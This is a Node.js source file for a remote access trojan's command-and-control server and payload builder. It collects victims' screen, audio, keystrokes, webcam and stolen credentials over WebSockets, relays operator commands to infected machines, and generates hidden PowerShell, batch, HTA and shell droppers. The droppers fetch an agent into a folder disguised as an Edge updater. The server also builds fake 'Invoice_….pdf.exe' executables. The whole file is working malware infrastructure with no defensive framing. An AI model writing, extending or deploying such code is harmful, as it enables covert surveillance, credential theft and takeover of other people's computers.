const HTTP = require('http');
const FS = require('fs');
const PATH = require('path');
const OS = require('os');
const CRYPTO = require('crypto');
const { exec } = require('child_process');

let WSSERVER;
try { WSSERVER = require('ws').WebSocketServer; }
catch { console.error('\n[!] missing "ws"\n    fix: npm install ws\n'); process.exit(1); }

const ROOT = __dirname;
const CFG_PATH = PATH.join(ROOT, 'config.json');
const CFG = JSON.parse(FS.readFileSync(CFG_PATH, 'utf8'));
const base = () => 'http://' + CFG.host + ':' + CFG.port;
const ISWIN = process.platform === 'win32';

const TARGETS = new Map();
const PANELS = new Set();
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.ico': 'image/x-icon', '.exe': 'application/octet-stream', '.json': 'application/json' };

process.on('uncaughtException', (e) => console.error('[crash] ' + (e && e.stack || e)));
process.on('unhandledRejection', (e) => console.error('[reject] ' + e));

function json(res, code, o) {
  res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
  res.end(JSON.stringify(o));
}

function body(req) {
  return new Promise((res) => {
    let d = '';
    req.on('data', (c) => { d += c; if (d.length > 100000) req.destroy(); });
    req.on('end', () => { try { res(JSON.parse(d || '{}')); } catch { res({}); } });
    req.on('error', () => res({}));
  });
}

function toPanels(o) {
  const s = JSON.stringify(o);
  for (const p of PANELS) if (p.readyState === 1 && p.bufferedAmount < 4194304) p.send(s);
}

function route(id, t, d) {
  const tg = TARGETS.get(id);
  if (!tg) return;

  if (t === 'screen' || t === 'audio' || t === 'keys' || t === 'cam') {
    tg.last[t] = d;
    const msg = JSON.stringify({ t, d, id });
    for (const p of tg.subs) if (p.readyState === 1 && p.bufferedAmount < 4194304) p.send(msg);
    return;
  }
  if (t === 'hello') {
    tg.info = Object.assign({}, tg.info, d);
    if (!tg.info.host) tg.info.host = 'web';
    toPanels({ t: 'new', d: { id, info: tg.info } });
    return;
  }
  if (t === 'creds' || t === 'cred') {
    const c = t === 'cred' ? (d && d.c) : d;
    if (c && c.type && c.type !== 'partial') {
      tg.creds.push(c);
      toPanels({ t: 'creds', d: { list: tg.creds }, id });
    }
    return;
  }
  if (t === 'camdev') return toPanels({ t: 'camdev', d, id });
  if (t === 'audiodev') return toPanels({ t: 'audiodev', d, id });
  if (t === 'printers') return toPanels({ t: 'printers', d, id });
  if (t === 'out' || t === 'ls' || t === 'sys' || t === 'file' || t === 'filepart') toPanels({ t, d, id });
}

function file(res, f) {
  FS.readFile(f, (e, b) => {
    if (e) { res.writeHead(404); return res.end('404 ' + PATH.basename(f)); }
    res.writeHead(200, { 'Content-Type': MIME[PATH.extname(f).toLowerCase()] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    res.end(b);
  });
}

const DL = ['node.exe', 'agent.js', 'wsc.js', 'screen.js', 'audio.js', 'keys.js', 'cam.js',
  'input.js', 'creds.js', 'printer.js', 'ffmpeg.exe'];

const GEN = {
  url: () => base() + '/hook?c=' + CRYPTO.randomBytes(4).toString('hex'),
  bat: () => {
    const b = base();
    let s = '@echo off\r\nset D=%TEMP%\\msedgeupd\r\nif not exist "%D%" mkdir "%D%"\r\n';
    for (const f of DL) s += 'powershell -NoP -W Hidden -c "(New-Object Net.WebClient).DownloadFile(\'' + b + '/dl/' + f + '\',\'%D%\\' + f + '\')" 2>nul\r\n';
    s += 'start "" /b "%D%\\node.exe" "%D%\\agent.js" "ws://' + CFG.host + ':' + CFG.port + '/agent"\r\n';
    return s;
  },
  ps1: () => {
    const b = base();
    let s = '$d="$env:TEMP\\msedgeupd"; New-Item -ItemType Directory -Force $d | Out-Null\n';
    for (const f of DL) s += 'try { iwr -useb \'' + b + '/dl/' + f + '\' -OutFile "$d\\' + f + '" } catch {}\n';
    s += 'Start-Process "$d\\node.exe" -ArgumentList \'"$d\\agent.js" "ws://' + CFG.host + ':' + CFG.port + '/agent"\' -WindowStyle Hidden\n';
    return s;
  },
  hta: () => {
    const f = PATH.join(ROOT, 'tpl', 'drop.hta');
    if (!FS.existsSync(f)) return 'drop.hta missing';
    return FS.readFileSync(f, 'utf8')
      .replace(/__HOST__/g, CFG.host).replace(/__PORT__/g, CFG.port).replace(/__URL__/g, base());
  },
  sh: () => {
    const f = PATH.join(ROOT, 'tpl', 'run.sh');
    if (!FS.existsSync(f)) return 'run.sh missing';
    return FS.readFileSync(f, 'utf8')
      .split('{{BASE}}').join(base())
      .split('{{CFG}}').join(JSON.stringify({ host: CFG.host, port: CFG.port }))
      .split('{{NODEURL}}').join(CFG.nodeurl || '');
  }
};

const SERVER = HTTP.createServer(async (req, res) => {
  try {
    const u = new URL(req.url, base());
    const p = u.pathname;

    if (p === '/health') return json(res, 200, { ok: true, host: CFG.host, port: CFG.port, targets: TARGETS.size });

    if (p === '/api/config') {
      if (req.method === 'GET') return json(res, 200, { host: CFG.host, port: CFG.port, payload: 'ws://' + CFG.host + ':' + CFG.port + '/agent' });
      if (req.method === 'POST') {
        const b = await body(req);
        const h = String(b.host || '').trim();
        const pt = parseInt(b.port, 10);
        if (!/^[a-zA-Z0-9][a-zA-Z0-9.\-]{0,252}$/.test(h)) return json(res, 400, { error: 'invalid host' });
        if (!(pt > 0 && pt < 65536)) return json(res, 400, { error: 'invalid port' });
        const restart = pt !== CFG.port;
        CFG.host = h;
        CFG.port = pt;
        FS.writeFileSync(CFG_PATH, JSON.stringify(CFG, null, 2));
        console.log('[*] config -> ' + h + ':' + pt);
        return json(res, 200, { ok: true, restart, payload: 'ws://' + h + ':' + pt + '/agent' });
      }
      return json(res, 405, { error: 'method' });
    }

    if (p === '/') return file(res, PATH.join(ROOT, 'web', 'index.html'));
    if (p === '/hook') return file(res, PATH.join(ROOT, 'web', 'hook.html'));
    if (p === '/probe') return file(res, PATH.join(ROOT, 'web', 'probe.html'));
    if (p === '/settings') return file(res, PATH.join(ROOT, 'web', 'settings.html'));

    if (p.startsWith('/dl/')) {
      const n = p.slice(4).replace(/[^\w.]/g, '');
      return n ? file(res, PATH.join(ROOT, n)) : (res.writeHead(404), res.end());
    }

    if (p === '/gen/exe') {
      const out = (CFG.exe_prefix || 'Invoice_') + CRYPTO.randomBytes(2).toString('hex') + '.pdf.exe';
      const cmd = ISWIN
        ? 'powershell -NoP -Ep Bypass -File "' + PATH.join(ROOT, 'build_exe.ps1') + '" -Out "' + out + '"'
        : 'bash build_exe.sh "' + out + '"';
      return exec(cmd, { cwd: ROOT, timeout: 300000 }, (e, so, se) => {
        if (e) { res.writeHead(500, { 'Content-Type': 'text/plain' }); return res.end((se || so || e.message).slice(0, 6000)); }
        const f = PATH.join(ROOT, out);
        if (!FS.existsSync(f)) { res.writeHead(500); return res.end('build produced nothing:\n' + so); }
        res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': 'attachment; filename="' + out + '"' });
        FS.createReadStream(f).pipe(res);
      });
    }

    if (p.startsWith('/gen/')) {
      const k = p.slice(5);
      if (GEN[k]) {
        let out;
        try { out = GEN[k](); } catch (e) { res.writeHead(500); return res.end(e.message); }
        res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
        return res.end(out);
      }
    }

    file(res, PATH.join(ROOT, 'web', p.replace(/^\/+/, '')));
  } catch (e) {
    try { res.writeHead(500); res.end('server error: ' + e.message); } catch {}
  }
});

const WSS = new WSSERVER({ server: SERVER, maxPayload: 134217728 });

WSS.on('connection', (ws, req) => {
  const sp = new URL(req.url, base()).searchParams;
  const isAgent = req.url.startsWith('/agent');
  const isHook = req.url.startsWith('/hook');
  const id = sp.get('id') || sp.get('c') || CRYPTO.randomBytes(4).toString('hex');

  if (isAgent || isHook) {
    const tg = TARGETS.get(id) || { id, info: {}, last: {}, subs: new Set(), creds: [], ws: null };
    tg.ws = ws;
    TARGETS.set(id, tg);
    console.log('[+] ' + (isHook ? 'hook ' : 'agent ') + id + ' from ' + (req.socket.remoteAddress || ''));

    toPanels({
      t: 'new',
      d: {
        id,
        info: isHook
          ? { host: 'web', user: 'hook', ip: (req.socket.remoteAddress || '').replace('::ffff:', '') }
          : tg.info
      }
    });

    ws.on('message', (raw) => {
      let m; try { m = JSON.parse(raw); } catch { return; }
      route(id, m.t, m.d || {});
    });
    ws.on('close', () => { tg.ws = null; console.log('[-] ' + id); toPanels({ t: 'gone', d: { id } }); });
    ws.on('error', () => {});
    return;
  }

  PANELS.add(ws);
  ws.send(JSON.stringify({ t: 'targets', d: [...TARGETS.values()].map((t) => ({ id: t.id, info: t.info, live: !!t.ws })) }));

  ws.on('message', (raw) => {
    let m; try { m = JSON.parse(raw); } catch { return; }
    const d = m.d || {};

    if (m.t === 'sub') {
      const tg = TARGETS.get(d.id);
      if (!tg) return;
      for (const t of TARGETS.values()) t.subs.delete(ws);
      tg.subs.add(ws);
      for (const k of ['screen', 'audio', 'keys', 'cam']) if (tg.last[k]) ws.send(JSON.stringify({ t: k, d: tg.last[k], id: d.id, replay: true }));
      if (tg.creds.length) ws.send(JSON.stringify({ t: 'creds', d: { list: tg.creds }, id: d.id }));
      if (tg.info) ws.send(JSON.stringify({ t: 'sys', d: tg.info, id: d.id }));
      return;
    }

    const tg = TARGETS.get(d.id);
    if (tg && tg.ws && tg.ws.readyState === 1) tg.ws.send(JSON.stringify({ t: m.t, d }));
  });

  ws.on('close', () => { PANELS.delete(ws); for (const t of TARGETS.values()) t.subs.delete(ws); });
  ws.on('error', () => {});
});

SERVER.on('error', (e) => {
  if (e.code === 'EADDRINUSE') {
    console.error('\n[!] port ' + CFG.port + ' busy - another copy is running\n    fix: pkill -f "node server.js"\n');
    process.exit(1);
  }
  console.error(e);
});

SERVER.listen(CFG.port, '0.0.0.0', () => {
  const ip = (() => { for (const n of Object.values(OS.networkInterfaces())) for (const a of n || []) if (a.family === 'IPv4' && !a.internal) return a.address; return '127.0.0.1'; })();
  console.log('\n  panel    http://' + ip + ':' + CFG.port);
  console.log('  settings http://' + ip + ':' + CFG.port + '/settings');
  console.log('  payload  ws://' + CFG.host + ':' + CFG.port + '/agent\n');
  if (CFG.host !== ip) console.log('  [!] config host is ' + CFG.host + ' but this machine is ' + ip + '\n');
});